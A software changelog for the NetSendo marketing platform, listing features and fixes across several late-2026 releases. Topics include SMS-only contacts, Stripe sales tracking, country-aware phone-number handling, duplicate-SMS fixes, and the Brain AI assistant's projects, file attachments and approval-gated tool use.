# Changelog

All notable changes to the NetSendo project are documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/),
and this project adheres to [Semantic Versioning](https://semver.org/).

## [Unreleased]

<!-- [AI_unreleased_notes] -->

### Fixed

- **A contact with only a phone number can be added to an SMS list.** Saving one in *Contacts → Add subscriber* ended in a server error on every installation: the form asks for a phone number alone when only SMS lists are ticked, but the contacts table required an e-mail address. A migration makes the address optional. An e-mail list still requires it.
  - The same now works through the API (`POST /api/v1/subscribers`, also when the request has no `email` at all, and `/subscribers/batch`), the list-key endpoint (`POST /api/v1/lists/{list}/subscribe`) and both imports, which accepted rows without an e-mail for an SMS list and then failed on each of them. `PUT /api/v1/subscribers/{id}` changes such a contact and does not take its phone number away.
  - Such a contact can be edited and deleted. The e-mail may be left empty only while the contact has no membership of an e-mail list, including lists it unsubscribed from or bounced on, and a contact without an e-mail must keep a phone number. The edit form marks the fields accordingly.
  - The sign-up event of a contact saved in the panel is sent for that contact. It used to be looked up again by e-mail or phone, and the phone part was not limited to the account.
- **An audience counts a contact without an e-mail as one person.** Recipients were made unique by e-mail address and exclusions were lists of addresses, so every contact without an address would have been one recipient, and a single such contact on an excluded list would have emptied the audience, of an e-mail campaign too. Contacts without an e-mail are now told apart, and excluded, as the contacts they are. The same applies to the schedule of a queue message and to the recipients list in message statistics.
  - An e-mail campaign has no recipient without an address, and the reach estimate of the e-mail editor counts accordingly.
- **Nothing tries to e-mail a contact that has no address.** Automations (`send_email`), funnel e-mail steps and funnel reminders skip it with the reason "Subscriber has no e-mail address" and go on; no e-mail of an autoresponder sequence is planned for it; the cron and the send job skip a queue entry that names it. The skip is not counted as an unsubscribe.
- **CRM:** the contact card opens for a contact without an e-mail, and one-to-one mail is blocked for it with its own reason, for people and for the Brain. Such a contact can be chosen in *New CRM contact*. A scanned business card with a phone number and no e-mail becomes its own contact, looked up by the number.
- The global search finds a contact by phone number, and names a contact without an e-mail by it, as do the recipients list of message statistics and the delete window.

**Not covered yet for a contact without an e-mail:**

- **Erasure (GDPR).** The register of erasure requests, the blocklist and the cleanup outside the database all go by e-mail address. *Delete → erase* refuses such a contact with a message that says so, and erases nothing in part.
- **Public subscription forms** identify a person by e-mail; a form needs its e-mail field.
- **The MCP client** (`create_subscriber`) still requires an e-mail address.

## [2.19.0] – Stripe in full and phone numbers by country - 2026-12-31

**Release date:** 2026-12-31

### Added

- **Several Stripe accounts per NetSendo account** (every licence plan). *Settings → Stripe* lists them, each with its own name, its own key or *Sign in with Stripe*, test or live mode and its own webhook address. A product is created under one of them and sold through it. The owner of the account can disconnect a connection or hand it over to another main account of the installation.
- **Every payment of a connected Stripe account is a sale in the sales ledger**, also one made outside NetSendo products: renewals of subscriptions, held payments once captured, payment methods that pay days later, refunds and lost disputes, which reduce revenue. Recording a payment creates no contact; purchases of NetSendo products run their purchase actions as before.
- **A shop order and its Stripe payment count as one sale** when buyer e-mail address, amount and currency match within 15 minutes.
- **Event delivery set up by NetSendo.** With a key that may write *Webhook Endpoints*, NetSendo adds the delivery at Stripe and there is no signing secret to paste. It needs a public `https://` address; adding the delivery by hand stays possible, and is how it works with *Sign in with Stripe*.
- **Journal of Stripe events** on the settings page: each event is handled once and shown as accepted, skipped with the reason, or failed. Entries are kept for 90 days and hold neither the content of the event nor e-mail addresses.
- **Payments of the last 12 months** are imported when an account is connected. They are marked as history and run no purchase actions, outgoing webhooks or commissions. An import that stops can be continued.
- **Comparison with Stripe**: every night for the last 3 days, weekly for the last 35 days, every hour for connections whose event delivery NetSendo did not set up, and with *Compare with Stripe now*. It adds payments and refunds that no event brought and shows the differences per currency. Disputes are not part of the comparison.
- **State of each connection** on the settings page: event delivery, history import and the last comparison.
- **Products that already exist in Stripe are brought into NetSendo** (every licence plan). *Sales → Stripe products → Bring in from Stripe* lists the active products of the chosen Stripe account with their price, and you choose all of them or only some. NetSendo changes nothing in Stripe: the product, its prices and the way people pay on your own site stay as they are.
- **A payment for a product you brought in is its sale in NetSendo,** also when nobody paid through a NetSendo link: a Stripe Checkout your own site starts, a Payment Link, a pricing table, a buy button or a subscription. The sale carries the name of the product. A purchase made in a Stripe Checkout also runs the product's sales funnel, the outgoing webhook and the partner commission; a subscription started without Stripe Checkout gets the name only. A single payment taken without Stripe Checkout and without an invoice names no product at Stripe, so it stays a payment without a product.
- **Earlier payments get their product too:** those of the last 3 days right after the products come in, those of the last 35 days with the weekly comparison. Older ones stay without a product.
- **Default country for phone numbers** (every licence plan). *Profile → Profile Information* has a new field for the account owner: the country of phone numbers that are saved without a country code. Team members use the owner's country and do not see the field. With *Automatic* chosen the country of the owner's time zone is used; when the time zone names no country (UTC, for example), the profile says that texts to numbers without a country code will not be sent until a country is chosen. Translations: en, pl, de, es.
  - An account created on the sign-up page takes the country of the browser's time zone. The account's time zone itself is not changed by this.
  - **For hosted installations:** `php artisan netsendo:bootstrap` takes `--phone-country=PL` (two letters). Without it `--locale=pl` means Poland; every other language leaves the country to the administrator's time zone and profile.
- **The panel shows the "First Thousand" programme while it is open.** An installation without GOLD now sees on the *Licence* page that GOLD costs 0 USD in the programme: it switches on at once for 30 days, and an opinion shared after 3 days keeps it on the installation with no end date. The note also says that the programme comes without priority support, names the regular price and links to the programme rules in the language of the panel. The same note replaces the price in the upgrade box of Campaign Architect and is shown in the dialog that opens on a GOLD feature. The button opens the same order as before.
  - The panel asks netsendo.com whether the programme takes new installations and keeps the answer for three hours, so after the programme closes a panel shows the offer at most that long. The request carries the NetSendo version and nothing about the installation or its account.
  - When the programme is closed or not announced, or the website does not answer within three seconds, the panel shows the regular price as before. A failed request is repeated after 15 minutes.
  - An installation with active GOLD sees no offer and does not ask the website.
  - Nothing changes in how licences are checked or activated.

### Changed

- **Stripe connections belong to a NetSendo account and are managed by its owner;** the team sees them.
- **Existing Stripe settings become the first connection during the update,** with its products and payments, and `/webhooks/stripe` keeps working with the signing secret it had. On an installation with several main accounts the connection belongs to the first main account, which can pass it to another one with *Hand over to another account* on the connection's card; payments recorded so far stay with the account they were recorded for, and new payments without a product go to the new owner.
- **After the update,** for the connection made from the existing settings:
  1. A restricted key needs more permissions; widen it at Stripe. Read: *Charges and Refunds, Invoices, Subscriptions, Customers, Disputes, Checkout Sessions, PaymentIntents, Balance*. Write: *Checkout Sessions, Products, Prices*, and *Webhook Endpoints* if NetSendo is to set up the event delivery.
  2. Press *Set up event delivery* on the connection's card, or add the event types listed on the card to your own delivery at Stripe. Disputes, failed payments and subscription changes arrive only as events; payments and renewals are also picked up by the comparison with Stripe.
  3. Press *Import the history* to bring in the payments of the last 12 months.
  4. A Stripe account is connected once. To use another key for it, choose *Change → Replace the key* on its card.
- **NetSendo now also stores the state of Stripe subscriptions and cases to follow up:** failed payments, abandoned checkouts, disputes and subscriptions that are ending. No screen shows them yet. The cases are kept for 12 months, and those of a person are deleted on an erasure request; the subscription state is kept for the accounts and possible claims.
- **NetSendo no longer changes or archives a product that was made in Stripe.** Its name, description and price are read from Stripe (bring it in again to refresh them); in NetSendo you switch it on and off, and deleting it removes it from NetSendo only. Until now deleting such a product archived it in Stripe, and changing its price in NetSendo switched its old price off there, which stops links that use it. A product NetSendo made itself is handled as before.
- **Products synced by an earlier version are protected only after you bring them in again:** NetSendo did not keep where a product was made, and learns it from Stripe then. Until that, do not delete them or change their price in NetSendo if a page sells them.
- ***Sync from Stripe* is now *Bring in from Stripe*.** Every product of the account is read, not only the first 100. A product with several prices takes its default price, a product you switched off in NetSendo stays off, and one you deleted in NetSendo comes back when you choose it. Products without an active price of a fixed amount are left out and counted in the message.
- **The update adds database tables and columns** through the usual migrations. The history import and the comparison need the queue worker and the scheduler.

### Fixed

- **Phone numbers are no longer treated as Polish by default.** A number saved without a country code was read as a Polish one or not read at all, whatever the account: Twilio put `+48` in front of any nine digits and a bare `+` in front of everything else, SMSAPI.pl put `48` in front of nine digits, the card scanner wrote `+48` on nine-digit numbers, and SMSAPI.com, Vonage, MessageBird and Plivo sent the digits as they were. An account in Brazil or Germany therefore texted numbers that do not exist or belong to somebody else. All six SMS providers (Twilio, SMSAPI.pl, SMSAPI.com, Vonage, MessageBird, Plivo) and the card scanner now read a number in one place, `App\Services\Phone\PhoneNumberNormalizer`, with the country of the account:
  - A number that starts with `+` or `00` goes to the country it names, whatever the account's country. Spaces, dashes and brackets are left out, and so are the zero in `+49 (0) 151…` and the home dialling prefix typed behind a country code (`+49 0151…`).
  - A number without a country code is read as a number of the account's country: `600 100 200` in a Polish account is `+48600100200` as before, `(11) 91234-5678` in a Brazilian account is `+5511912345678`, `0151 23456789` in a German one is `+4915123456789`.
  - **A number without a country code is not sent when the account's country is not known, or when it is not a valid number of that country.** Nothing goes to the provider: the message fails with the code `INVALID_NUMBER` and a sentence that says what to do, the way a number refused by the provider fails (webhook `sms.failed`). Before, such a number was sent with a made-up country code. In a batch the other recipients are still sent.
  - This is stricter than before for Polish accounts too: nine digits in a range the Polish numbering plan does not list, or a number written with a leading zero (`0600 100 200`), were sent to the provider and are now refused before that. Written with `+48` such a number is sent as written.
  - The card scanner keeps a number it cannot read this way as it is printed on the card, and the AI model is no longer told to add a country code of its own.
- **The phone field of a contact no longer rewrites a saved number.** Opening a contact whose number had no country code, or the code of a country missing from the field's list, cut up to three leading digits off and put `+48` in front; saving the contact stored that. The field now shows such a number whole with no country chosen (*No country code*) and saves only what you change. An empty field starts on the account's country instead of Poland, and that country is added to the list when it is not one of the 49 the field offers.
- **For self-hosters (phone numbers):**
  - **Accounts that exist keep Poland** (migration `2026_12_31_100000`), with one exception: an account whose time zone lies in another country and whose contacts hold no nine-digit number without a country code takes the country of its time zone. Check *Profile → Default country for phone numbers* after the update if you send texts. An account abroad that sends nine-digit Polish numbers only over the API, with no such contact saved, must choose Poland there itself.
  - New PHP package `giggsey/libphonenumber-for-php-lite` (Apache-2.0), the numbering plans of all countries. The Docker image installs it; an installation from source needs `composer install`.
  - The setting `sms.default_country_code` (`SMS_DEFAULT_COUNTRY_CODE`) is removed. Nothing read it.
  - API: `POST /api/v1/sms/send` and `/sms/batch` accept numbers as before; what happens to a number without a country code is described in [`docs/API_DOCUMENTATION.md`](docs/API_DOCUMENTATION.md).
  - **Not tried yet:** no text was sent through a real provider account; every provider was checked against simulated answers. The migration and the new feature tests ran on SQLite and on MySQL 8.0, the rest of the suite on SQLite only. The pages were tried in a browser on a local copy with an SQLite database.
  - Covered by `tests/Unit/PhoneNumberNormalizerTest.php`, `tests/Feature/PhoneCountryTest.php`, `tests/Feature/SmsRecipientNumberTest.php`, `tests/Feature/CardIntelPhoneCountryTest.php` and `tests/Feature/PhoneCountrySettingTest.php`.
- **A text could be sent up to three times through Vonage, MessageBird or Plivo, and was shown as failed.** These three providers built their "sent" answer with the details of the message where its price belongs, which PHP refuses with a `TypeError`. The error came right after the provider had accepted the text, nothing caught it, and the queue ran the job again: with three attempts the recipient could get the same text three times, while the panel, `GET /api/v1/sms/status/{id}` and the webhook `sms.failed` reported a failure. The test send of an SMS in the panel answered with an error for a text that had arrived. Twilio and SMSAPI were not affected. The three providers now report an accepted text as sent, with the provider's id and the details of its answer; an accepted answer that carries no id is a success too (`provider_message_id` is `null` in `sms.sent`).
  - **A text is asked of the provider once.** `SendSmsJob` (campaigns, autoresponders, the SMS API) and `SendFunnelSmsJob` (funnel SMS steps) retry only what fails before the provider is asked. From that moment nothing fails the job. A counter, queue entry, webhook or log line that cannot be written after the provider accepted the text is logged, and the text stays sent. When sending itself breaks so that nobody can tell whether the provider has the text, it fails once with the new code `UNCONFIRMED` (webhook `sms.failed`) and a reason that says the text may have gone out; it is not put among the failed jobs, so `queue:retry` cannot send it again.
  - **Changed for custom code:** before, an exception thrown by a provider driver was retried up to three times. The six built-in drivers do not throw one: they answer a gateway error as a refusal, which was never retried. For them only the defect above changes.
  - **A failed text shows its reason.** The job wrote the reason into a field the queue entry does not have, so it was dropped, and a failed SMS was listed without one, in a contact's message history for example. It is now stored in `error_message`, as for e-mails, and cleared when the text is sent later.
  - **For self-hosters (SMS):** NetSendo cannot tell which texts went out more than once before the update. With Vonage, MessageBird or Plivo, an SMS that is listed as failed and has no reason may have been delivered, up to three times; the provider's own log shows it. Do not send "the failed ones" again without looking there.
  - **Not covered:** a queue worker that is killed between the provider's answer and the end of the job (a server restart in that very second) still has its job run again by the queue.
  - **Not tried yet:** nothing was sent through a real Vonage, MessageBird or Plivo account. The answers in the tests have the shape the providers' public documentation gives.
  - Covered by `tests/Feature/SmsSentOnceTest.php`, on a real database queue. Two tests of `tests/Feature/SmsWebhookEventsTest.php` and one of `tests/Feature/ErasureOutsideDatabaseTest.php` that described the old retry now fail before the provider is asked. [`docs/N8N_SMS_IMPLEMENTATION.md`](docs/N8N_SMS_IMPLEMENTATION.md) describes `UNCONFIRMED`.

### Security

- **One locked PHP package updated to a release without a published advisory.** The *Dependency Audit* reported a low-severity advisory for `nette/utils` 4.1.6; the lock file now holds 4.1.7. Only `composer.lock` changed; `composer.json` is as it was.

## [2.18.0] – Sales on the dashboard and integrations with one button - 2026-12-30

**Release date:** 2026-12-30

### Added

- **Sales results on the dashboard.** The dashboard now starts with money. For the chosen period (7, 30 or 90 days) it shows revenue, the number of sales, the average sale and refunds, each next to the period before, with a line of revenue per day. In every plan.
  - **Latest payments** lists the last entries with the buyer, the product, the amount and the campaign or funnel the sale is assigned to. The buyer opens the contact, the campaign opens its statistics.
  - **Where the sales came from** splits revenue into sales assigned to your campaigns and funnels and sales with no click in a NetSendo e-mail before the purchase.
  - Revenue is sales minus refunds. Currencies are never added together: the one with the largest revenue is shown in the tiles and the others in a line below. Days follow the time zone of your account.
  - Won CRM deals and purchase goals of funnels are shown separately, as declared values outside revenue.
  - An account with no payment recorded yet sees a short invitation to connect Stripe, Polar, Tpay, WooCommerce or Shopify. The administrator can hide it.
- **Sales page** (*Sales → Sales*). Every payment, refund and declared value of the account in one list, with filters for the period, the kind of entry, the source, the assignment and the currency, a search by buyer, e-mail address or product, a sum of the list per currency and a CSV export of what the filters show. The figures of the dashboard link to this list with the same period and filter.
- **Ready integrations in Brain → Tools** (GOLD). Aderlo Cloud, Telofia, Voxiora, GAPLI, AI Agent HUB Social Media, Higgsfield and Stripe are connected with one button, with no server address to enter. NetSendo opens the service's own sign-in page, and after the sign-in you come back to the tool list of the new connection.
  - The same button is on the Marketplace pages of Aderlo Cloud, Telofia and Voxiora, which no longer show a server address. The pages also say whether the service is connected or its sign-in was not finished.
  - New Marketplace pages: **GAPLI** (dropshipping: products, marketplace offers, orders, your store), **AI Agent HUB Social Media** (posts, Reels and Stories on a calendar, comments, statistics) and **Higgsfield** (AI images, animations and videos, as material for e-mails, campaigns, posts and reels). Higgsfield and AI Agent HUB Social Media charge the credits of your account there, so give the tools that create or publish a level at which Brain asks you first.
  - A service is asked for every permission it announces, so that its own sign-in page can offer all of them. What a connection may do is chosen there and by the level of each tool.
  - Stripe here is Brain's access to Stripe's tool server, separate from *Settings → Stripe* (payments and sales). Stripe ends such a sign-in after 14 days; the connection then asks to be connected again.
  - Guide: [`docs/BRAIN_TOOL_CONNECTIONS.md`](docs/BRAIN_TOOL_CONNECTIONS.md).
- **The knowledge base has its own page.** *NetSendo Brain → Knowledge base* is a new entry in the Brain menu, right after *Projects*. It opens on a table of contents: one card for every project with the number of its entries, the newest titles and the categories, and one card for the shared knowledge that belongs to no project. A search box finds an entry by the words of its title or content in all projects at once and opens it where it belongs. Choosing a card shows the knowledge of that project, and that is where entries are added, edited, switched off and moved.
- **A goal can be added on the page of a project.** The tab *Work and results* of a project has an *Add goal* button. The goal belongs to that project, so Brain works on it with the project's lists and knowledge. Adding a goal needs GOLD, as before.

### Changed

- **The dashboard's marketing figures moved below the sales results** and got the heading *Marketing*. On an account without recorded payments the dashboard looks as before, with the invitation above the figures.
- **The README describes NetSendo as an autonomous sales system** and names NetSendo Cloud for those who do not want to run a server; the installer names it too, when Docker is missing and at the end.
- **After signing in to a tool server you land on its tool list.** The return from a server's sign-in page opens the tools of the new connection, where each tool gets its level.
- **The Marketplace pages of Aderlo Cloud, Telofia and Voxiora no longer open *Add connection* with an address filled in.** A link of the form `/brain/tools?add=<key>` now opens the tools page without a dialog.
- **The knowledge base left the settings of Brain.** The settings page keeps a short card with a link to the new page. Nothing was deleted or moved between projects: entries that had no project are listed as *Shared knowledge* and can be moved to a project from there. The settings of semantic search (GOLD) moved to the new page too.
- An account without Brain projects sees the whole knowledge base on the new page at once, with a hint that projects can keep the knowledge of separate businesses apart.

### Fixed

- **Brain → Tools took some servers with a sign-in for servers that need a pasted token.** A server may name, in its refusal, the sign-in document of its whole site and keep the one of the tool server at the standard place for its address (GAPLI does). NetSendo now reads that one; it counts only when it names the address of the tool server itself.

## [2.17.0] – Files in the Brain chat and projects in Brain - 2026-12-30

**Release date:** 2026-12-30

### Security

- **Brain's segmentation agent works on the tags of its own account.** The tag count it gives the AI model, the tag distribution and the segment suggestions now read only the tags of the account Brain runs for. This matters on installations with more than one account.
- **A deal or task created by Brain's CRM agent is linked only to the account's own records.** The contact, company and deal named in a plan step are looked up in the account first; one that is not found there is left out, and the deal or task is created without that link.

### Added

- **Files in the Brain chat** (every licence plan). Add JPG, PNG, WebP, GIF or PDF files to a message with the button, by dragging or by pasting: at most 5 per message, 10 MB a photo, 20 MB a PDF. No password-protected PDFs and no HEIC.
  - Of a PDF Brain reads the first 100 pages, the first 20 also as pictures. Files of the last 20 messages go to the model with each question, which costs tokens each time: about 1,000–1,500 per picture.
  - Agents, tool tasks and goals get a written description of the files, not the files. Reading them for that is one more model call.
  - What a file contains is treated as data, not as instructions, but a hostile document may still try to steer the model. This matters most in full automatic.
  - Files are kept on the private disk, served only to their owner and deleted with the conversation. Uploads never sent are removed by the daily maintenance once they are 24 hours old.
  - Files cannot be added over the API or the MCP connector.
  - Guide: [`docs/BRAIN_CHAT_FILES.md`](docs/BRAIN_CHAT_FILES.md).
- **The Telegram bot reads photos and PDFs** (GOLD), also pictures sent as a file and albums.
- **Brain picks another provider when a model turns pictures down.** **This can be a provider with a paid API key,** also when a ChatGPT plan is chosen.
- **Notices under an answer** say which model answered and what of the files was left out.
- **For self-hosters:** the Docker image now has `poppler-utils` and GD with JPEG and WebP. New switches `BRAIN_ATTACHMENTS_ENABLED` and `BRAIN_POPPLER_PATH`. Without poppler photos work and PDFs are refused with a clear sentence.
- **Projects in Brain** (every licence plan, no limit on their number). A project is one of your separate businesses. *Brain → Projects* creates, edits, archives, restores and deletes them. A project has a name, up to 10 other names (domains, other spellings), a description (up to 2,000 characters) and rules (up to 3,000), its own knowledge next to the shared one, its own contact lists, mailboxes and products, and the connected tools that serve it (GOLD, with `BRAIN_TOOLS_ENABLED=true`). NetSendo ticks the lists, mailboxes and products whose names match; you check them and save. Projects belong to the user, like the rest of Brain.
  - A project **steers Brain and does not forbid**: a request that names a list of another business is carried out, and the plan and its report say *Outside the project*. In full automatic nothing is asked.
  - CRM, automations, funnels, forms and templates stay shared by the whole account.
  - Your knowledge entries stay shared until you move them to a project, one by one or many at once. Nothing is moved by itself.
  - An account without projects works as before. What is new for it in the panel: the *Projects* page in the menu, a chapter in the Brain guide and a line on the licence page.
- **A conversation knows its project.** *Automatic*: Brain recognises the project in the model call it makes anyway, moves to another one when a message is clearly about it, and says so. A project chosen by hand stays; Brain only offers to switch. *No project*: Brain works on the whole account, and requests that name no recipients pick them from the whole account as before. The same choice is on Telegram with `/projects` and `/project` (GOLD, as the Telegram bot is).
  - Recognition can be wrong. The chat shows the project and lets you change it.
- **Inside a project** Brain reads the project's description, rules and knowledge and the shared knowledge, and another project's knowledge when a message names it. It shows the project's lists first, with their descriptions, picks recipients only from them when a request names none (a project without lists gets no send, and Brain says so), and counts the project's people, campaigns and sales. CRM numbers stay those of the whole account and are marked so.
  - **The sender follows the recipients.** When no recipient list has a mailbox of its own and all of them belong to one project, Brain writes that project's default mailbox on the message, if the mailbox is active, allows that kind of message and has not reached its daily limit. Otherwise the mailbox is chosen as before, which can be another business's. Campaigns you create and send yourself are not changed.
  - **The weekly send limit counts per project** and separately for the lists of no project, so six projects can send up to six limits a week. Campaigns sent by hand take a place too; a campaign to lists of two projects takes one in each. As before, the limit holds back only what Brain sends.
- **Background work per project** (GOLD, as autonomy is). *Brain → Monitor* gets the switch *General work on the whole account* (on by default) and each project the switch *Brain works by itself* (off by default). General work covers the whole account except the lists of projects that work by themselves, **so it can also write to the lists of a project whose switch is off.** With a project’s switch off, its goals and the campaigns already planned for it still go on; with both switches off Brain does what you ask and carries on goals and planned campaigns. Background work, goals and planned campaigns included, runs only while background work itself is on, and follows the work mode: goals the global one, planned campaigns that of the campaign agent. In *Full autonomy* goals and planned campaigns are carried out. In *Semi-auto* the next step of a goal waits for your approval, while a planned campaign that falls due is marked as waiting and is not sent: as before this release, nothing in the panel or on Telegram approves it. In *Manual* neither goes out. One report has a part for each project that works by itself. **Each switched-on project adds at least one AI call per cycle, plus its tasks.**
- **Projects in the Monitor and in the results.** The Monitor can be narrowed to one project, and a goal can have one (setting and changing goals is GOLD). A project's card shows 30 days of revenue and this week's sends against the limit; its page also the number of sales, the active goals and the last plans. A sale gets the project of the product sold, otherwise that of the lists of the campaign it came from. Changing a project's lists or products works past sales out again; deleting a list or product does not move them. The sales of an archived project are worked out again without it, and again when you bring it back.
  - Sales from WooCommerce, Shopify and the purchase webhook get a project only through a campaign click.
- **Projects over the API and MCP.** `/api/v1/brain/projects` reads and writes projects and their lists, mailboxes, products and tools; chat, conversations, knowledge and plans take a project. What could be assigned to a project (the names of all lists, mailboxes, products and tool servers) is shown only to a key with `brain:write`. New MCP tools: `list_brain_projects`, `get_brain_project`, `create_brain_project`, `update_brain_project`, `delete_brain_project`, `get_brain_project_resources` and `set_brain_project_resources` (154 tools). The AI connector (`/mcp`) has them with this update; the npm client `@netsendo/mcp-client` gets them, and the project choice of its chat tools, with the package's next release. See [`docs/API_DOCUMENTATION.md`](docs/API_DOCUMENTATION.md).
- **Not tried yet:** nothing of projects has been tried with a real AI provider or a real Telegram bot. The seven MCP project tools were tried with the npm client against a local instance, not against a live one, and not through the AI connector (`/mcp`).
- **For self-hosters (projects):** new tables and columns arrive with the usual migrations on update. With a very large Brain execution log or sales ledger the update takes longer, because MySQL rebuilds each of these tables once and holds back writes to it meanwhile. After the lists or products of a project change, or a project is archived, restored or deleted, past sales are worked out again by the queue worker; with `QUEUE_CONNECTION=sync` that runs inside the saving request. `php artisan brain:recalculate-sale-projects` (optionally `--user=<id>`) runs the same by hand.

### Fixed

- **Connecting a ChatGPT plan now moves all of Brain to the plan.** Until now only the Brain model changed, so a kind of task with its own provider under *Brain → Settings → Advanced model settings* kept using that provider and its API key. The first connection now resets the Brain model and the models assigned to kinds of tasks, for everybody in the installation; the sign-in window says so. Afterwards you can assign another provider to a task again and it is kept. Signing in again changes nothing.
  - If you connected a plan on 2.16.0, set the tasks under *Advanced model settings* to *Default* yourself and save.
- **Connecting a tool server no longer sends client details nobody typed** (GOLD, since 2.14.0). The closed section *I have my own client details* of *Add connection* kept its two fields in the page, where a browser's password manager could fill them with a saved login, and their values were sent on *Connect*. NetSendo then took them for an application registered by hand and did not register itself, so the server's sign-in page answered that the application is not registered. The fields are now in the page only while the section is open, closing the section empties them, and they are sent only while it is open.
  - A connection that stays at *sign-in not finished* for this reason keeps the wrong details: remove it and add it again. What was filled in is stored encrypted with the connection, was not sent to the tool server apart from the client ID in the address of its sign-in page, and is deleted with the connection.
- **Fields for keys, tokens and secrets ask browsers and password managers not to fill in a saved login.** This covers the token and client secret of a tool server and the key fields of the Stripe, Polar, Tpay, WooCommerce, Calendly, Zoom and Google integration settings, where a login filled in unseen could be saved in place of the key.
- **A tool task answered on a ChatGPT plan is recorded under the plan's name.** The answer of such a task was stored under the bare model name, so the chat showed it without the plan mark and cost summaries priced its tokens as API usage.
- **The Telegram bot no longer drops photos, documents and captions without a word.**
- **A failed or empty answer in the Brain chat no longer leaves an empty bubble:** the chat shows the sentence that says what went wrong.
- **The Telegram bot sends a long answer in parts and no longer loses an answer Telegram cannot parse:** that one is sent as plain text.
- **Error lines in the log and error answers of the Telegram bot no longer contain the address the bot uses to reach Telegram.**
- **Brain's weekly digest reaches Telegram.** Sending it failed every time, also through `POST /brain/api/digest/send`. In the scheduled run (`brain:run-cron`) the failure ended the run at the account whose digest was due, and the accounts after it waited for the next run. A digest that cannot be sent is now written to the log and the run goes on. A long digest goes out in parts, and `telegram_sent` in the answer of `POST /brain/api/digest/send` is false when Telegram did not take it.
- **The weekly digest is also sent after a scheduled run that found no tasks.** Such a run sent its cycle report and skipped the digest, so an account with a small list and no hot leads never got one.
- **Brain's list steps *clean bounced* and *tag subscribers* work for one chosen list.** With a list named they failed with a database error (`Unknown column 'contact_list_id'`), and *tag subscribers* failed without a list as well. Both now work on the members of the list.

### Changed

- **Permissions of a tool server are chosen on the server's own page** (GOLD). *Add connection* no longer opens with a list of permissions to tick: you press *Connect* and choose on the server's sign-in page. The list is still there under *Ask for fewer permissions*, closed until you open it, for a server whose page gives no choice; closing it clears the ticks.

## [2.16.0] – Brain works on your ChatGPT plan - 2026-12-29

**Release date:** 2026-12-29

### Added

- **ChatGPT plan** (experimental, every licence plan). *Settings → AI Integrations → ChatGPT* connects a ChatGPT plan by signing in with a code, without an API key. Only the installation's administrator can connect, test, change or disconnect it.
  - While it works it is the first choice for AI text work: Brain's chat (written live), Brain's work with connected tools and the AI assistants that use the default provider. The first connection makes it Brain's model for the administrator who made it; users who had explicitly chosen another integration keep it. In the editors' AI assistants it is preselected.
  - The models offered are those of your ChatGPT account; *Test connection* reads them again.
  - Semantic search of the knowledge base (GOLD), voice transcription and reading images stay on an API-key provider (search also on a local Ollama, GOLD).
  - Work done by Brain counts against the same usage limits as your own ChatGPT conversations. When the limit is reached or the sign-in expires, the next connected AI provider answers at once and works until the plan is back; with none, Brain says what is wrong with the plan. A running task with connected tools ends and says so. The administrator who connected the plan gets one notification. **A provider with an API key is paid by use: if you do not want it to take over, keep no API key connected.**
  - The plan also rests, with its own notification, when the ChatGPT account does not include this access or OpenAI does not accept connections from the server.
  - NetSendo shows a cost of 0 for work on the plan and records it under the model name with "(ChatGPT plan)".
  - What is sent goes to your ChatGPT account and follows its settings; on personal plans conversations may be used to improve the provider's models until you switch that off under *Data controls*. The ChatGPT terms of use bind the account owner, and the provider may limit or switch off this access at any time.
  - To switch the feature off, set `AI_CHATGPT_PLAN_ENABLED=false` in `.env`; a stored connection stays. New database columns are added by the usual migrations.
  - Guide: [`docs/CHATGPT_PLAN.md`](docs/CHATGPT_PLAN.md).

### Changed

- **Brain's settings** no longer list an inactive Ollama integration in the model picker.
- **A model assigned to a Brain task together with an AI integration** is no longer carried over to another integration when that integration cannot be used; the task then runs on Brain's own integration with that integration's model.
- **An AI assistant in the editors** whose chosen AI integration was switched off while the page was open is now answered by the default integration, with that integration's model, instead of an error.
- **Answers of Brain's agents in the chat** are now shown and counted in Brain's AI usage under the model the agent last used, not under the model set for the conversation.

## [2.15.0] – Brain uses connected tools - 2026-12-29

**Release date:** 2026-12-29

### Added

- **Brain uses the connected tools** (GOLD, `BRAIN_TOOLS_ENABLED=true`). The account owner asks in the panel chat; Brain's AI model picks among the switched-on tools, calls them and reports what was done. API keys, the MCP connector, Telegram and team members do not start it. It needs a model that can call tools, the queue worker and the scheduler.
  - *With approval* (default) runs *Reads* tools at once and asks before a *Changes*, *Sends* or *Irreversible* call, on a card with everything that would be passed on. A request expires after 24 hours. *Full automatic* asks about nothing and is switched on only through a confirmation window; switching back to *With approval* applies at once, also to a running task. A task started *With approval* keeps asking until it ends; a task started in *Full automatic* stops asking when you switch back to it.
  - Limits per task (steps, uses of tools, minutes of work, tokens) and per day (tasks, sends, changes, irreversible actions), and at most 5 recipients in one message by default. *Brain → Tools → Limits* changes them.
  - *Stop all tools* stops calls to connected tools with one click; a connection can be paused. A request that waits while the tools are stopped is kept and can be approved after *Allow again*. *Stop this task* ends one task; so does a message that is only a stop word such as "stop", when it answers Brain's message about that task. While Brain's simulation mode is on, only reading calls are made, also in a task already running and for a request already waiting.
  - A *Sends* call by e-mail is refused when a recipient is marked *Do not write*, has a status other than active, was deleted or is on the suppression list. Unsubscribing from a list alone does not block it, and tools without an e-mail recipient are not checked.
  - Built-in reading look-ups: find a person, a person's card, their one-to-one mail threads, the knowledge base, the offers.
- **Journal of tool calls** under *Brain → Monitor → Tool calls*.
- **Tool calling for AI providers:** OpenAI, Anthropic, Google Gemini, Grok, OpenRouter and Ollama, where the chosen model supports it.
- **Retention and erasure.** Task content is removed after 30 days: the request, what was passed on, tool answers and the exchange with the model are stored encrypted, Brain's final answer and rejection notes are not. The record of what was called, when and by whose decision is removed after 12 months (`brain:operator-prune`, daily). Erasing a person empties the stored task content in which their e-mail address appears. Your messages and Brain's answers stay in the chat conversation, also past an erasure. `brain:operator-tend` (every 5 minutes) expires unanswered requests and ends interrupted tasks.
- **Settings in `.env`:** `BRAIN_OPERATOR_TASK_TOKENS` (default 300000) and `BRAIN_OPERATOR_OLLAMA_NUM_CTX` (default 16384). New database tables are added by the usual migrations.
  - Guide: [`docs/BRAIN_TOOL_CONNECTIONS.md`](docs/BRAIN_TOOL_CONNECTIONS.md), with the limits of this version.

### Changed

- **Chat of NetSendo Brain,** for an owner with a tool switched on: a request that needs a connected tool goes to the tools, and a short reply to such an answer goes back to them. Accounts with no switched-on tool are answered as before.
- **Brain → Tools** shows how Brain uses the tools (mode, limits, waiting requests, stop) and lets a connection be paused. The Marketplace pages of the tool services say that Brain now uses switched-on tools.
- What is sent to the AI provider now includes, in such a task, what is passed to the tools and what they answer.

## [2.14.1] – Marketplace pages for Aderlo Cloud, Telofia and Voxiora - 2026-12-28

